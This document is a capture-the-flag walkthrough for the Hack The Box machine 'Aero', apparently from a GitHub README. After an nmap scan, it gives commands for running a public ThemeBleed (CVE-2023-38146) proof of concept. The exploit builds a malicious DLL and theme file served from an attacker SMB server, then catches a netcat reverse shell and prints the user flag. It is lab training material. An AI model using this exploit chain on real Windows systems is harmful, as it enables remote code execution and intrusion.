# Aero-HTB

Innitial nmap report:
````
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-01 09:52 -0300
Nmap scan report for 10.129.229.128
Host is up (0.24s latency).

PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 10.0
|_http-title: Aero Theme Hub
|_http-server-header: Microsoft-IIS/10.0
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 10|11|2008|7 (91%)
OS CPE: cpe:/o:microsoft:windows_10 cpe:/o:microsoft:windows_11 cpe:/o:microsoft:windows_server_2008:r2 cpe:/o:microsoft:windows_7
Aggressive OS guesses: Microsoft Windows 10 1703 or Windows 11 21H2 - 23H2 (91%), Microsoft Windows 11 24H2 (88%), Microsoft Windows 11 21H2 (88%), Microsoft Windows 7 or Windows Server 2008 R2 (85%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

TRACEROUTE (using port 80/tcp)
HOP RTT       ADDRESS
1   157.47 ms 10.10.16.1
2   315.29 ms 10.129.229.128

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 22.82 seconds
````

There is only por 80 open, so that means that there is only one http webservice rolling, let's check it out:

<img width="1437" height="722" alt="image" src="https://github.com/user-attachments/assets/057aa619-e60e-46c7-9be2-5f5f012d9621" />

That is pretty self explanatory. This is a soon to be repository for windows themes. The important part is here:

<img width="1102" height="722" alt="image" src="https://github.com/user-attachments/assets/a7aeb866-9ab4-414c-94d7-240c902bdf7c" />

We can upload files to the webserver right this way. I dug around and found that it accepts .theme and .themepack files. I googled "windows 11 .theme cve" and found this: https://github.com/Jnnshschl/CVE-2023-38146. In here there is a python script that automates most of the hard work for us, we just need to install the required dependecies.

First, download the github repo:
````
git clone https://github.com/Jnnshschl/CVE-2023-38146.git
````
Move into it:
````
cd CVE-2023-38146
````
Then make a venv:
````
python -m venv .
````
Activate it:
````
source venv/bin/activate
````
Next install the requirements:
````
pip install -r requirements.txt
````
Once that's finished:
````
sudo apt update
sudo apt install g++-mingw-w64-x86-64
sudo apt install g++-mingw-w64-x86-64-posix
````
The last step is to check witch python is going to execute the PoC.
````
which python
which pip
````
Since the SMB listener binds to port 445, we need to execute the PoC with sudo. But the python that executes MUST be the python that the venv uses, so make sure of that.
Now execute the PoC:
````
sudo python themebleed.py -r <your-ip> -p <desired-port>
[sudo] password for spaz: 
2026-12-02 18:54:22,336 INFO> ThemeBleed CVE-2023-38146 PoC [https://github.com/Jnnshschl]
2026-12-02 18:54:22,336 INFO> Credits to -> https://github.com/gabe-k/themebleed, impacket and cabarchive

2026-12-02 18:54:24,476 INFO> Compiled DLL: "./tb/Aero.msstyles_vrf_evil.dll"
2026-12-02 18:54:24,479 INFO> Theme generated: "evil_theme.theme"
2026-12-02 18:54:24,480 INFO> Themepack generated: "evil_theme.themepack"

2026-12-02 18:54:24,480 INFO> Remember to start netcat: rlwrap -cAr nc -lvnp 8888
2026-12-02 18:54:24,480 INFO> Starting SMB server: 10.10.17.219:445

2026-12-02 18:54:24,482 INFO> Config file parsed
2026-12-02 18:54:24,483 DEBUG> Callback added for UUID 4B324FC8-1670-01D3-1278-5A47BF6EE188 V:3.0
2026-12-02 18:54:24,483 DEBUG> Callback added for UUID 6BFFD098-A112-3610-9833-46C3F87E345A V:1.0
2026-12-02 18:54:24,484 INFO> Config file parsed
2026-12-02 18:54:24,484 INFO> Config file parsed
````

Good. Open a new shell and start a nc listener:
````
rlwrap -cAr nc -lvnp 8888
````

Now we go back to the webpage and upload the file that'll force windows eleven to download the reverse shell:

<img width="1737" height="292" alt="image" src="https://github.com/user-attachments/assets/225281fb-8734-4f02-9ac0-877ac496feba" />

Upload succeeds:

<img width="796" height="206" alt="image" src="https://github.com/user-attachments/assets/1c2f1843-35f1-47ba-8ff4-145b510f23e0" />

Almost immediately we have confirmation of the download:

<img width="1910" height="753" alt="image" src="https://github.com/user-attachments/assets/1933cc08-1d4b-4bc4-a446-ebdfbaf72c51" />

And we have reverse shell as sam:

````
└─$ rlwrap -cAr nc -lvnp 8888
listening on [any] 8888 ...
connect to [10.10.17.219] from (UNKNOWN) [10.129.229.128] 63383
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

Install the latest PowerShell for new features and improvements! https://aka.ms/PSWindows

PS C:\Windows\system32> whoami
whoami
aero\sam.emerson
PS C:\Windows\system32> type \users\sam.emerson\desktop\user.txt
type \users\sam.emerson\desktop\user.txt
65b3f997c2a224651ea48154a1923343
PS C:\Windows\system32> 
````


